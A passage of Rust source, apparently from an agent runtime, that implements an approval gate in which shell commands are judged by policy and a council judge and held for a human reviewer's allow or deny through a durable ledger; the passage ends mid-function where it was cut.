//! Approval decisions shared by `kj` effectful verbs and `shell_write`.
//!
//! Policy evaluates the whole submission before redeeming any prior answer; new asks and
//! auto-decisions commit before publishing to the ledger flow bus. Redemption is single-use
//! and preserves the ask's captured cwd; result-review answers belong to their retained
//! execution owner.

use crate::runtime::context_shell::ShellCwd;
use std::path::PathBuf;
use std::sync::Arc;

use approval_ledger::types::{
    ApprovalStatus, AskVerdict, NewAsk, NewAskEnv, NewOption, NewPlanCommand,
    NewPlanStatement, NewPlanVar, NewPlannedValue, Origin, VarBinding,
};

use kaijutsu_types::{AskRef, AskStatus, ContextId, PrincipalId};

use crate::flows::SharedLedgerFlowBus;
use crate::kernel_db::{KernelDb, KernelDbError, KernelDbResult};
use crate::kj::env_snapshot::{self, AskEnvEntry};
use crate::kj::KjCaller;

/// How a gate wait ended — kept distinct from policy denial so faults don't read as refusals.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(crate) enum GateVerdict {
    Allowed,
    Denied,
    /// Ledger/context fault; fail-closed, not a policy verdict.
    Unavailable,
    /// Waiting on reviewer via `kj ledger`; fail-closed (`allowed() == false`).
    Pending,
}

/// Cross-crate conversion (`ask_status_covers_every_ledger_status` checks variant names).
pub(crate) fn ask_status(status: ApprovalStatus) -> AskStatus {
    match status {
        ApprovalStatus::Pending => AskStatus::Pending,
        ApprovalStatus::Claimed => AskStatus::Claimed,
        ApprovalStatus::Allowed => AskStatus::Allowed,
        ApprovalStatus::Denied => AskStatus::Denied,
        ApprovalStatus::Expired => AskStatus::Expired,
        ApprovalStatus::Abandoned => AskStatus::Abandoned,
    }
}

/// Build the durable-ask reference an outcome carries.
pub(crate) fn ask_ref(request_id: String, status: ApprovalStatus) -> AskRef {
    AskRef { request_id, status: ask_status(status) }
}

#[derive(Debug, Clone)]
pub(crate) struct GateOutcome {
    pub verdict: GateVerdict,
    pub ask: Option<AskRef>,
    pub reason: String,
    /// Redeemed approvals carry their captured cwd (including unset pin); rules use current cwd.
    pub cwd: ShellCwd,
    /// What an allowed run is held to.
    pub check: crate::council::programs::RunCheck,
}

/// Pending reason when `exec_source` is `Some` (kept named for layering tests).
pub const PENDING_REASON_EXECUTES: &str = "nothing was run. The assigned reviewer answers with `kj ledger \
     allow '<id>'` and the command runs in the directory this ask recorded, with the values it recorded, if \
     the scripts it runs are still the same; `kj ledger deny '<id>'` runs nothing.";

/// Pending reason when `exec_source` is `None` (caller must retry once answered).
pub const PENDING_REASON_RETRY: &str = "nothing was run. The assigned reviewer answers with `kj ledger \
     allow '<id>'` or `kj ledger deny '<id>'`, then run the same command again — \
     an allowed ask authorizes it exactly once.";

impl GateOutcome {
    pub fn allowed(&self) -> bool {
        matches!(self.verdict, GateVerdict::Allowed)
    }

    pub fn ask_summary(&self) -> String {
        format!("{} — {}", self.ask_description(), self.reason)
    }

    pub fn ask_description(&self) -> String {
        match &self.ask {
            Some(a) => format!("ask {} ({})", a.request_id, a.status),
            None => "no new ask was recorded".to_string(),
        }
    }

    /// A program that calls `kj yield` and would have to wait. A stored ask
    /// could run it after its turn has ended.
    fn yield_not_allowed() -> Self {
        Self {
            verdict: GateVerdict::Denied, ask: None, reason: super::yield_intent::NOT_ALLOWED.into(),
            cwd: ShellCwd::Context, check: Default::default(),
        }
    }

    fn unavailable_without_row(reason: String) -> Self {
        Self { verdict: GateVerdict::Unavailable, ask: None, reason, cwd: ShellCwd::Context, check: Default::default() }
    }
}

/// One statement inside a [`GateSpec`]. Free variables in `vars` prevent the
/// ledger from learning standing ALLOW rules.
#[derive(Debug)]
pub(crate) struct GatedStatement {
    pub rendered: String,
    pub statement_kind: String,
    pub vars: Vec<(String, VarBinding)>,
    /// Position in the original source (`PlannedStatement::index` before filtering),
    /// or `None` for synthetic `kj`-verb statements. Never recompute from `statements`.
    pub source_index: Option<usize>,
}

/// One gated action answered as a single ask.
#[derive(Debug)]
pub(crate) struct GateSpec {
    pub publishes_pair: bool,
    pub tool_call: Option<kaijutsu_types::BlockId>,
    pub origin: Origin,
    pub instance: String,
    pub tool: String,
    pub hook_id: Option<String>,
    pub description: String,
    /// Raw typed target reference (or submitted source text for `shell_write`).
    pub authorized_label: String,
    pub statements: Vec<GatedStatement>,
    /// Executable command text (verbatim), distinct from `authorized_label` and `rendered`.
    pub exec_source: Option<String>,
    pub exec_stdin: Option<String>,
    pub planned: Vec<kaish_kernel::PlannedStatement>,
}

/// Stable, origin-namespaced content address for `approval_statements.statement_digest`.
pub(crate) fn statement_digest(origin: Origin, rendered: &str) -> String {
    match origin {
        Origin::KjVerb => format!("kj-verb:v1:{rendered}"),
        Origin::ShellGate => format!("shell-stmt:v1:{rendered}"),
        Origin::Hook => format!("hook:v1:{rendered}"),
        Origin::HookResult => format!("hook-result:v1:{rendered}"),
        Origin::Drift => format!("drift:v1:{rendered}"),
        Origin::Refusal => format!("refusal:v1:{rendered}"),
        Origin::Board => format!("board:v1:{rendered}"),
        Origin::ConsoleAssist => format!("console-assist:v1:{rendered}"),
    }
}

fn caller_context_bytes(caller: &KjCaller) -> Vec<u8> {
    caller
        .inv.context_id
        .map(|c| c.as_bytes().to_vec())
        .unwrap_or_default()
}

/// Appended to per-ask `description` (never `rendered`, which is content-addressed).
fn render_env_note(env: &[AskEnvEntry]) -> String {
    let parts: Vec<String> = env
        .iter()
        .map(|e| match &e.value {
            Some(v) => format!("{}={v:?}", e.name),
            None => format!("{} is unset", e.name),
        })
        .collect();
    format!(
        "NOTE: at ask time {} — an approval runs with exactly these values.",
        parts.join(", ")
    )
}

/// Take a rule's allow away from each statement of `spec` in `scripted`,
/// the planned indexes of those that run a script file. A person's own
/// rules stand.
pub(crate) fn uncover_script_statements(
    db: &crate::kernel_db::KernelDb,
    policy: &mut super::gate_policy::PolicyEvaluation,
    spec: &GateSpec,
    actor: kaijutsu_types::PrincipalId,
    scripted: &std::collections::HashSet<usize>,
) {
    if scripted.is_empty() || db.is_live_person(actor).unwrap_or(false) {
        return;
    }
    policy.uncover_scripts(|i| {
        spec.statements.get(i).and_then(|s| s.source_index).is_some_and(|index| scripted.contains(&index))
    });
}

/// The scripts a run nobody read may run: none, except in a person's own
/// shell and under a sandbox's uncovered-allow posture.
pub(crate) fn scripts_unread(
    db: &crate::kernel_db::KernelDb,
    actor: kaijutsu_types::PrincipalId,
    layers: super::gate_policy::Layers<'_>,
) -> Result<Option<Vec<crate::council::programs::JudgedFile>>, String> {
    let person = db.is_live_person(actor).map_err(|e| format!("the gate could not read the actor's character sheet: {e} (fail-closed)"))?;
    Ok((!person && !layers.config.allows_uncovered(layers.performer)).then(Vec::new))
}

/// An ask's `env` rows name variables, and also the script files it was
/// raised over, by path and hash. These prefixes mark the files: a script the
/// run reads, and one the command writes before it runs it. Neither is a
/// shell variable name.
const SCRIPT_ROW: &str = "kj.script:";
const WRITTEN_ROW: &str = "kj.written:";

/// The script files recorded for an answered ask, as the run is held to them.
pub(crate) fn approved_check(
    db: &crate::kernel_db::KernelDb,
    request_id: &str,
) -> Result<crate::council::programs::RunCheck, String> {
    use crate::council::programs::{JudgedFile, RunCheck};
    let env = db.ask_env(request_id).map_err(|e| format!("what this ask recorded could not be read: {e}"))?;
    let mut check = RunCheck { approved: true, ..Default::default() };
    let mut scripts = Vec::new();
    for row in env.into_iter().filter(|row| !crate::runtime::remote_run::RemoteSubmission::is_row(&row.name)) {
        let (path, written) = match (row.name.strip_prefix(SCRIPT_ROW), row.name.strip_prefix(WRITTEN_ROW)) {
            (Some(path), _) => (path, false),
            (_, Some(path)) => (path, true),
            (None, None) => {
                check.values.push((row.name, row.value));
                continue;
            }
        };
        let file = JudgedFile { path: path.to_string(), sha256: row.value.unwrap_or_default() };
        if !written {
            check.files.push(file.clone());
        }
        scripts.push(file);
    }
    check.scripts = Some(scripts);
    Ok(check)
}

async fn build_ask(
    kernel: &crate::Kernel,
    caller: &KjCaller,
    spec: &GateSpec,
    remote_mode: Option<crate::runtime::remote_run::RemoteRequestMode>,
) -> Result<(NewAsk, Option<crate::runtime::remote_run::RemoteSubmission>), String> {
    // A bound context's workspace program runs on its provider: the ask keeps
    // what is sent there, and nothing of the kernel's own shell or files.
    let remote = match (caller.inv.context_id, spec.exec_source.as_deref()) {
        (Some(context), Some(_))
            if matches!(crate::execution::classify_planned(&spec.planned), crate::execution::ProgramTarget::Workspace) =>
        {
            let db = kernel.kernel_db().lock();
            crate::runtime::remote_run::authorize_project_shell(
                &db, kernel.execution(), context, caller.inv.actor_id, spec.tool == "shell_readonly",
            )?;
            crate::runtime::remote_run::RemoteSubmission::capture(&db, context)?
        }
        _ => None,
    };
    if remote_mode.is_some() && remote.is_none() {
        return Err("the workspace execution binding was lost; no ask was opened and nothing ran".into());
    }
    // Literal project `kj` calls go directly to the dispatcher. The gate
    // still records and judges them, but no shell reads a cwd or environment.
    // In particular, inspecting a receipt must survive project revocation.
    let kernel_call = if let (Some(context), Some(_)) = (caller.inv.context_id, spec.exec_source.as_deref())
        && matches!(crate::execution::classify_planned(&spec.planned), crate::execution::ProgramTarget::KernelKj(_))
    {
        kernel.kernel_db().lock().has_project(context).map_err(|error| error.to_string())?
    } else {
        false
    };
    let (cwd, mut env, path) = match caller.inv.context_id.filter(|_| remote.is_none() && !kernel_call) {
        Some(context) => {
            let inputs = crate::runtime::context_shell::ContextShellInputs::load(
                kernel, context, spec.tool == "shell_readonly", ShellCwd::Context,
            ).await.map_err(|error| error.to_string())?;
            let env = env_snapshot::values_from_inputs(&inputs, &spec.planned);
            // A name is looked up on PATH whether or not the text reads it, so
            // an approval runs with the PATH this ask was judged under.
            let path = (spec.planned.iter().any(|s| !s.plan.commands.is_empty())
                && !env.iter().any(|entry| entry.name == "PATH"))
            .then(|| AskEnvEntry { name: "PATH".to_string(), value: inputs.environment().remove("PATH") });
            (inputs.cwd.map(|path| path.to_string_lossy().into_owned()), env, path)
        }
        None => (remote.as_ref().map(|remote| remote.rel_cwd.clone()), Vec::new(), None),
    };
    if let Some(remote) = &remote {
        let mode = remote_mode.ok_or("the remote execution mode was not validated; no ask was opened and nothing ran")?;
        env = remote.rows(&spec.planned, mode)?;
    }
    let description = if let Some(remote) = &remote {
        let mode_note = match remote_mode {
            Some(crate::runtime::remote_run::RemoteRequestMode::Background {}) => {
                " Mode: background (provider default limit 1800s).".to_string()
            }
            Some(crate::runtime::remote_run::RemoteRequestMode::Foreground { timeout_ms }) => {
                format!(" Mode: foreground (timeout {timeout_ms} ms).")
            }
            Some(crate::runtime::remote_run::RemoteRequestMode::GuardedCommit { timeout_ms, .. }) => {
                format!(" Mode: foreground (timeout {timeout_ms} ms). Approval is for the inspected commit only.")
            }
            None => String::new(),
        };
        let sent: Vec<String> = env
            .iter()
            .filter_map(|row| crate::runtime::remote_run::RemoteSubmission::variable(row))
            .collect();
        format!(
            "{}\n\nNOTE: this runs on execution provider {}, workspace {}, not on the kernel's host.{}{}",
            spec.description,
            remote.binding.provider,
            remote.binding.workspace,
            mode_note,
            if sent.is_empty() { String::new() } else { format!(" Sent with it: {}.", sent.join(", ")) },
        )
    } else if env.is_empty() {
        spec.description.clone()
    } else {
        format!("{}\n\n{}", spec.description, render_env_note(&env))
    };
    env.extend(path);
    // The reviewer reads what the command will run, and the run is held to it.
    let mut scripts = Vec::new();
    let mut description = description;
    if !kernel_call && let (Some(context), Some(command)) = (caller.inv.context_id, spec.exec_source.as_deref()) {
        let resolve_cwd = cwd.clone().filter(|_| remote.is_none())
            .unwrap_or_else(|| crate::runtime::shell_state::no_cwd_dir().to_string_lossy().into_owned());
        let (text, read) = crate::council::evidence::for_reviewer(kernel, caller, context, command, &spec.planned, &resolve_cwd).await;
        description.push_str(&text);
        scripts = read
            .into_iter()
            .map(|(path, sha256, written)| AskEnvEntry {
                name: format!("{}{path}", if written { WRITTEN_ROW } else { SCRIPT_ROW }),
                value: Some(sha256),
            })
            .collect();
    }

    env.extend(scripts);
    let ask = NewAsk {
        context_id: caller_context_bytes(caller),
        actor_id: caller.inv.actor_id.as_bytes().to_vec(),
        reviewer_id: Vec::new(),
        principal_id: caller.inv.principal_id.as_bytes().to_vec(),
        origin: spec.origin,
        instance: Some(spec.instance.clone()),
        tool: Some(spec.tool.clone()),
        hook_id: spec.hook_id.clone(),
        description,
        env: env
            .into_iter()
            .map(|e| NewAskEnv { name: e.name, value: e.value })
            .collect(),
        statements: spec
            .statements
            .iter()
            .map(|s| NewPlanStatement {
                statement_digest: statement_digest(spec.origin, &s.rendered),
                rendered: s.rendered.clone(),
                statement_kind: s.statement_kind.clone(),
                // A synthetic single command wrapping the whole rendered
                // text — NOT kaish's real per-command/per-arg structure.
                // `rendered` (shown verbatim by `kj ledger show`) is the
                // full-fidelity surface the reviewer reads; this satisfies the
                // schema's NOT NULL `approval_plan_commands` row without
                // claiming a command-level breakdown this gate doesn't
                // build. Threading kaish's real `PlannedCommand` tree
                // through here is future work.
                commands: vec![NewPlanCommand {
                    name: spec.tool.clone(),
                    args: vec![NewPlannedValue::Plain(s.rendered.clone())],
                    redirects: vec![],
                    backgrounded: false,
                }],
                vars: s
                    .vars
                    .iter()
                    .map(|(name, binding)| NewPlanVar {
                        name: name.clone(),
                        binding: *binding,
                    })
                    .collect(),
            })
            .collect(),
        authorized_label: Some(spec.authorized_label.clone()),
        cwd,
        exec_source: spec.exec_source.clone(),
        exec_stdin: spec.exec_stdin.clone(),
        continuation_epoch: None,
        rc_run_id: None,
        expires_at: None,
        options: vec![
            NewOption {
                option_id: "allow_once".into(),
                label: "Allow once".into(),
                kind: "allow_once".into(),
            },
            NewOption {
                option_id: "deny".into(),
                label: "Deny".into(),
                kind: "deny".into(),
            },
        ],
        signals: vec![],
    };
    Ok((ask, remote))
}

/// Publish a hint notification after a ledger transaction has committed.
/// Failures are logged and swallowed; the ledger is authoritative.
pub(crate) fn announce_ledger_change(
    db: &Arc<parking_lot::Mutex<KernelDb>>,
    bus: &SharedLedgerFlowBus,
) {
    let generation = {
        let db = db.lock();
        match approval_ledger::generation::current(db.conn_for_ledger()) {
            Ok(g) => g,
            Err(e) => {
                tracing::warn!(
                    "approval-ledger generation unreadable, skipping the change \
                     notification (subscribers find out on their next poll): {e}"
                );
                return;
            }
        }
    };
    bus.publish(crate::flows::LedgerFlow::Changed { generation });
}

/// Non-blocking gate evaluation: rules -> redeemable prior answer -> durable ask.
///
/// For `Origin::ShellGate`, consults the council (`crate::council::gate::consult`)
/// and records shadow state when enabled in `gate.toml`.
pub(crate) async fn run_gate(
    kernel: &Arc<crate::Kernel>,
    caller: &KjCaller,
    spec: GateSpec,
    ledger_flows: &SharedLedgerFlowBus,
    config: &super::gate_policy::GateConfigLoad,
) -> GateOutcome {
    run_gate_with_remote_mode(kernel, caller, spec, ledger_flows, config, None).await
}

pub(crate) async fn run_gate_with_remote_mode(
    kernel: &Arc<crate::Kernel>,
    caller: &KjCaller,
    spec: GateSpec,
    ledger_flows: &SharedLedgerFlowBus,
    config: &super::gate_policy::GateConfigLoad,
    remote_mode: Option<crate::runtime::remote_run::RemoteRequestMode>,
) -> GateOutcome {
    // Policy alone decides a yield, so no judge is consulted about one.
    if spec.origin != Origin::ShellGate || super::yield_intent::in_program(&spec.planned) {
        return run_gate_recorded_with_remote_mode(kernel, caller, spec, ledger_flows, config, None, false, remote_mode, &|_, _| Ok(())).await;
    }
    let shadow = crate::council::shadow::record_call(kernel, caller.inv.context_id, &spec, config).await;
    let (outcome, bump_flavor) = match crate::council::gate::consult(kernel, caller, &spec, config).await {
        Ok(mut council) => {
            if let (Some(council), Some(judge)) = (council.as_mut(), shadow.as_ref().and_then(|s| s.judge_read())) {
                council.set_judge(judge);
            }
            let bump_flavor = council.as_ref().and_then(|c| c.submission_bump()).map(|b| b.flavor);
            let outcome = run_gate_recorded_with_remote_mode(kernel, caller, spec, ledger_flows, config, council, false, remote_mode, &|_, _| Ok(())).await;
            (outcome, bump_flavor)
        }
        Err(reason) => (GateOutcome::unavailable_without_row(reason), None),
    };
    if let Some(shadow) = shadow {
        crate::council::shadow::record_outcome(kernel, shadow, &outcome, bump_flavor.as_deref());
    }
    outcome
}

/// The ask that still holds this submission: one still open, or an answer
/// nobody has collected, raised in the caller's context for the same
/// executable source or the same statements under the same label. A council
/// verdict never revives or bypasses an earlier ask, so a submission an ask
/// holds is decided by the escalate path, where step 2 delivers that answer
/// or leaves it to its owner.
pub(crate) fn ask_holding_submission(
    db: &KernelDb,
    spec: &GateSpec,
    caller: &KjCaller,
) -> KernelDbResult<Option<String>> {
    ask_holding_rule_caller(db, spec, &super::gate_policy::RuleCaller::of(caller))
}

pub(crate) fn ask_holding_rule_caller(
    db: &KernelDb,
    spec: &GateSpec,
    caller: &super::gate_policy::RuleCaller,
) -> KernelDbResult<Option<String>> {
    let Some(context_id) = caller.context_id else { return Ok(None) };
    let conn = db.conn_for_ledger();
    let context = context_id.as_bytes().to_vec();
    let principal = caller.principal_id.as_bytes().to_vec();
    let digests = submission_digests(spec);
    let digest_refs: Vec<&str> = digests.iter().map(String::as_str).collect();
    if let Some((request_id, _)) = approval_ledger::ask::find_redeemable(
        conn, &digest_refs, &spec.authorized_label, Some(&context), Some(&principal), caller.actor_id.as_bytes(),
    )? {
        return Ok(Some(request_id));
    }
    let same = |row: &approval_ledger::types::ApprovalRow| asks_about_submission(db, spec, &digests, row);
    for row in approval_ledger::ask::list_unresolved_for_context(conn, &context)? {
        if same(&row)? {
            return Ok(Some(row.request_id));
        }
    }
    for answer in approval_ledger::ask::undelivered_answers(conn)? {
        if answer.context_id != context {
            continue;
        }
        if let Some(row) = db.get_approval(&answer.request_id)?
            && same(&row)?
        {
            return Ok(Some(row.request_id));
        }
    }
    Ok(None)
}

/// The statement digests an ask for `spec` records, in statement order.
fn submission_digests(spec: &GateSpec) -> Vec<String> {
    spec.statements.iter().map(|s| statement_digest(spec.origin, &s.rendered)).collect()
}

/// Whether `row` asked about this submission: the same executable source, or
/// the same statements (`digests`), in order and with repetition, under the
/// same label.
fn asks_about_submission(
    db: &KernelDb,
    spec: &GateSpec,
    digests: &[String],
    row: &approval_ledger::types::ApprovalRow,
) -> KernelDbResult<bool> {
    if spec.exec_source.is_some() && row.exec_source == spec.exec_source {
        return Ok(true);
    }
    if row.authorized_label.as_deref() != Some(spec.authorized_label.as_str()) {
        return Ok(false);
    }
    let held = approval_ledger::ask::load_ask_statements(db.conn_for_ledger(), &row.request_id)?;
    Ok(held.iter().map(|s| s.statement.statement_digest.as_str()).eq(digests.iter().map(String::as_str)))
}

/// A human-allowed ask for this submission whose run has not settled, by the
/// identity rule of [`ask_holding_submission`]. The approval worker collects
/// an answer before it runs the command, so from its claim until the run
/// completes no open ask or uncollected answer shows the run. An allowed ask
/// with no recorded run counts as unsettled. Reads under the caller's
/// database guard, so a council allow applied under the same guard cannot
/// miss a claim made after an earlier check.
pub(crate) fn approved_run_unsettled(
    db: &KernelDb,
    spec: &GateSpec,
    caller: &KjCaller,
) -> KernelDbResult<Option<String>> {
    let (Some(context_id), Some(source)) = (caller.inv.context_id, spec.exec_source.as_deref()) else {
        return Ok(None);
    };
    let digests = submission_digests(spec);
    let collected = approval_ledger::ask::list_collected_allows(
        db.conn_for_ledger(), context_id.as_bytes(), source, &spec.authorized_label,
    )?;
    for request_id in collected {
        let Some(row) = db.get_approval(&request_id)? else { continue };
        if !asks_about_submission(db, spec, &digests, &row)? {
            continue;
        }
        let settled = crate::shell_operations::ShellOperationRegistry::get_by_ask_in(db, &request_id, context_id)?
            .is_some_and(|state| state.completed_at.is_some());
        if !settled {
            return Ok(Some(request_id));
        }
    }
    Ok(None)
}

/// The key a judge-allowed statement's decision names.
fn judge_key(spec: &GateSpec, index: usize, judge: &crate::council::gate::JudgeVerdict) -> String {
    match (spec.origin, spec.statements.get(index).and_then(|s| s.source_index)) {
        (Origin::ShellGate, Some(source)) => format!("statement #{source} {}", judge.allow_key()),
        _ => judge.allow_key(),
    }
}

/// Verify the addressed context in the transaction that makes an approval
/// durable. `build_ask` awaits after the early guard, so that guard alone
/// cannot order archive against ask creation or redemption.
fn require_live_context_for_gate(db: &KernelDb, context_id: ContextId) -> KernelDbResult<()> {
    crate::runtime::admission::ContextAdmission::acquire(db, context_id)
        .map(|_| ())
        .map_err(KernelDbError::Validation)
}

/// Record caller/judge state atomically in the ask transaction.
/// With `force_human` (used when
/// `gate.toml` explicitly marks a tool call `ask`): standing `Allow` rules
/// cannot short-circuit it and the opened ask routes strictly to the live
/// lineage person.
#[allow(clippy::too_many_arguments)]
pub(crate) async fn run_gate_recorded_ex(
    kernel: &Arc<crate::Kernel>,
    caller: &KjCaller,
    spec: GateSpec,
    ledger_flows: &SharedLedgerFlowBus,
    config: &super::gate_policy::GateConfigLoad,
    judge: Option<crate::council::gate::JudgeVerdict>,
    force_human: bool,
    record: &(dyn Fn(&rusqlite::Connection, &str) -> crate::kernel_db::KernelDbResult<()> + Send + Sync),
) -> GateOutcome {
    run_gate_recorded_with_remote_mode(kernel, caller, spec, ledger_flows, config, judge, force_human, None, record).await
}

#[allow(clippy::too_many_arguments)]
pub(crate) async fn run_gate_recorded_with_remote_mode(
    kernel: &Arc<crate::Kernel>,
    caller: &KjCaller,
    spec: GateSpec,
    ledger_flows: &SharedLedgerFlowBus,
    config: &super::gate_policy::GateConfigLoad,
    judge: Option<crate::council::gate::JudgeVerdict>,
    force_human: bool,
    remote_mode: Option<crate::runtime::remote_run::RemoteRequestMode>,
    record: &(dyn Fn(&rusqlite::Connection, &str) -> crate::kernel_db::KernelDbResult<()> + Send + Sync),
) -> GateOutcome {
    let mut judge = judge.filter(|_| !super::yield_intent::in_program(&spec.planned));
    // A bump refuses before the gate runs, so the rules and asks the judge
    // was consulted under are read again first: one that arrived while the
    // judge read decides the submission, and the bump is dropped.
    if judge.as_ref().is_some_and(|c| c.submission_bump().is_some())
        && let Ok(gate_config) = config
    {
        let scripted = match caller.inv.context_id {
            Some(context) => crate::council::evidence::statements_running_scripts(kernel, context, &spec.planned).await,
            None => Default::default(),
        };
        let decided = {
            let db = kernel.kernel_db().lock();
            super::gate_policy::performer_of(&db, caller.inv.context_id).and_then(|performer| {
                let layers = super::gate_policy::Layers { config: gate_config, performer: performer.as_ref() };
                crate::council::gate::decided_without_council(&db, &spec, caller, layers, &scripted)
            })
        };
        match decided {
            Ok(Some(why)) => {
                tracing::info!("{why}; the judge's bump is not applied");
                judge = None;
            }
            Ok(None) => {}
            Err(reason) => return GateOutcome::unavailable_without_row(reason),
        }
    }
    let tool_call_block = spec.tool_call;
    if let Some(verdict) = judge.as_mut()
        && let Some(refused) = refuse_bump(kernel, caller, verdict, tool_call_block).await
    {
        return refused;
    }
    let recorded = std::sync::OnceLock::new();
    let mut outcome = run_gate_once(kernel, caller, spec, ledger_flows, config, judge.as_ref(), force_human, remote_mode, &recorded, record).await;
    let Some(mut judge) = judge else { return outcome };
    if let Some(context_id) = caller.inv.context_id {
        kernel.hud().record_vibe(context_id, judge.vibe.as_deref());
        if let Some(call_id) = tool_call_block {
            let stamp = judge.hud_stamp(outcome.allowed(), None);
            let _ = kernel.blocks().update_summary(context_id, &call_id, |prev| {
                let (existing_gloss, _) = kaijutsu_present::kaish::split_tool_summary(prev);
                kaijutsu_present::kaish::merge_tool_summary(existing_gloss, Some(&stamp))
            });
        }
    }
    if outcome.allowed() && judge.allows() {
        outcome.check = judge.run_check();
    }
    // A report stops an autonomous seat once its ask exists; the decision
    // is recorded with the ask, so a linked record means the ask exists.
    let reported = judge.report(kernel, caller, recorded.get().is_some());
    if let Some(decision_id) = recorded.get() {
        if outcome.verdict == GateVerdict::Pending {
            outcome.reason.insert_str(0, if reported { "[gate report] " } else { "[gate ask] " });
        }
        judge.observe(kernel.clone(), decision_id.clone());
        return outcome;
    }
    let written = {
        let db = kernel.kernel_db().lock();
        record_unlinked_judge_decision(db.conn_for_ledger(), &judge)
    };
    match written {
        Ok(decision_id) => {
            judge.observe(kernel.clone(), decision_id);
            outcome
        }
        Err(e) => GateOutcome {
            verdict: GateVerdict::Unavailable,
            ask: outcome.ask,
            cwd: ShellCwd::Context,
            reason: format!(
                "{} — and the judge's decision could not be recorded: {e} (fail-closed — a ledger \
                 fault, not a decision)",
                outcome.reason
            ),
            check: Default::default(),
        },
    }
}

/// How many recorded doubts the streak count reads past.
const DOUBTS_READ_PAST: u32 = 200;

/// Bumper mode: refuse a submission the judge bumped, with no ask. The
/// bump is recorded as an unlinked decision, so the same submission sent
/// again is decided again; nothing here closes it the way a durable denial
/// does. Returns the refusal, or `None` to go on: the verdict is no bump;
/// the submission has been bumped `bump_limit` times and asks, carrying the
/// bumps' flavors (`JudgeVerdict::at_bump_limit`); or this bump would
/// make `[judge] escalate`'s streak and asks, carrying the streak
/// (`JudgeVerdict::escalated`). A refused bump is recorded as
/// `seat_bump`, which is what the streak counts.
async fn refuse_bump(
    kernel: &Arc<crate::Kernel>,
    caller: &KjCaller,
    judge: &mut crate::council::gate::JudgeVerdict,
    tool_call: Option<kaijutsu_types::BlockId>,
) -> Option<GateOutcome> {
    let bump = judge.submission_bump()?;
    let context = caller.inv.context_id?;
    let limit = judge.bump_limit();
    // Count and record under one guard so concurrent bumps cannot both see
    // the same streak. The template read must not hold the database lock.
    let (attempt, written) = {
        let db = kernel.kernel_db().lock();
        let history = approval_ledger::council::list_bump_flavors(
            db.conn_for_ledger(), context.as_bytes(), judge.submission_digest(),
        );
        let history = match history {
            Ok(history) => history,
            Err(e) => {
                return Some(GateOutcome::unavailable_without_row(format!(
                    "the judge could not count earlier bumps of this submission: {e} \
                     (fail-closed — a ledger fault, not a decision)"
                )));
            }
        };
        // What the judge said before, for the person this goes to. A read
        // that fails leaves the ask without it; the ask is still made.
        let said = |digest: Option<&str>, limit: u64| {
            approval_ledger::council::list_bump_reasons(db.conn_for_ledger(), context.as_bytes(), digest, limit as u32)
                .unwrap_or_else(|error| {
                    tracing::warn!(%error, "the earlier refusals could not be read");
                    Vec::new()
                })
        };
        if limit.is_some_and(|limit| history.len() as u64 >= limit) {
            tracing::info!(bumps = history.len(), limit = ?limit, "the submission reached its bump limit; it asks");
            let reasons = said(Some(judge.submission_digest()), history.len() as u64);
            judge.at_bump_limit(history, reasons);
            return None;
        }
        // A doubt is refused however often it comes: only stops make a streak.
        if bump.flavor != crate::council::gate::DOUBT
            && let Some(escalate) = judge.escalate()
        {
            let filter = approval_ledger::council::SubmissionFilter {
                context_id: Some(context.as_bytes().to_vec()),
                since_ms: Some(kaijutsu_types::now_millis() as i64 - escalate.minutes as i64 * 60_000),
                // Doubts are dropped below, so read past them.
                limit: (escalate.bumps as u32).saturating_add(DOUBTS_READ_PAST),
            };
            let streak = approval_ledger::council::list_council_submissions(db.conn_for_ledger(), &filter).map(|mut rows| {
                rows.retain(|row| row.flavor.as_deref() != Some(crate::council::gate::DOUBT));
                rows.truncate(escalate.bumps as usize);
                approval_ledger::council::bump_streak(&rows)
            });
            match streak {
                Ok(streak) => {
                    let count = streak.as_ref().map_or(0, |s| s.count) as u64;
                    if count + 1 >= escalate.bumps {
                        let streak = streak.unwrap_or(approval_ledger::council::BumpStreak {
                            count: 0,
                            first_at: 0,
                            last_at: 0,
                            flavors: Vec::new(),
                        });
                        tracing::info!(bumps = count, minutes = escalate.minutes, "the seat's bump streak escalates; it asks");
                        let reasons = said(None, count);
                        judge.escalated(&streak, escalate.minutes, reasons);
                        return None;
                    }
                }
                Err(e) => {
                    return Some(GateOutcome::unavailable_without_row(format!(
                        "the judge could not read this seat's bump streak: {e} \
                         (fail-closed — a ledger fault, not a decision)"
                    )));
                }
            }
        }
        let attempt = history.len() as u64 + 1;
        judge.refused_as(&bump.flavor);
        let written = require_live_context_for_gate(&db, context)
            .map_err(|e| e.to_string())
            .and_then(|()| record_unlinked_judge_decision(db.conn_for_ledger(), judge).map_err(|e| e.to_string()));
        (attempt, written)
    };
    match written {
        Ok(decision_id) => {
            kernel.hud().record_vibe(context, judge.vibe.as_deref());
            if let Some(call_id) = tool_call {
                let stamp = judge.hud_stamp(false, Some((attempt, limit, &bump.flavor)));
                let _ = kernel.blocks().update_summary(context, &call_id, |prev| {
                    let (existing_gloss, _) = kaijutsu_present::kaish::split_tool_summary(prev);
                    kaijutsu_present::kaish::merge_tool_summary(existing_gloss, Some(&stamp))
                });
            }
            let message = crate::council::gate::bump_message(kernel, &bump, attempt, limit).await;
            tracing::info!(attempt, limit = ?limit, flavor = %bump.flavor, "the judge bumped the submission; nothing ran");
            judge.observe(kernel.clone(), decision_id);
            Some(GateOutcome {
                verdict: GateVerdict::Denied,
                ask: None,
                cwd: ShellCwd::Context,
                reason: format!("[gate bump] Nothing ran. No ask opened. No report issued.\n{message}"),
                check: Default::default(),
            })
        }
        Err(e) => Some(GateOutcome::unavailable_without_row(format!(
            "the judge bumped this submission, and the bump could not be recorded: {e} \
             (fail-closed — a ledger fault, not a decision)"
        ))),
    }
}

/// Record a judge decision no ask links to, with its reviewer skips, in one
/// transaction, and return its id.
fn record_unlinked_judge_decision(
    conn: &rusqlite::Connection,
    judge: &crate::council::gate::JudgeVerdict,
) -> approval_ledger::error::Result<Vec<u8>> {
    let tx = rusqlite::Transaction::new_unchecked(conn, rusqlite::TransactionBehavior::Immediate)?;
    let decision_id = judge.insert_within(&tx, None)?;
    tx.commit()?;
    Ok(decision_id)
}

#[tracing::instrument(
    name = "approval.gate",
    skip_all,
    fields(
        principal.id = %caller.inv.principal_id,
        actor.id = %caller.inv.actor_id,
        reviewer.id = tracing::field::Empty,
        context.id = tracing::field::Empty,
        ask.id = tracing::field::Empty,
    )
)]
#[allow(clippy::too_many_arguments)]
async fn run_gate_once(
    kernel: &crate::Kernel,
    caller: &KjCaller,
    spec: GateSpec,
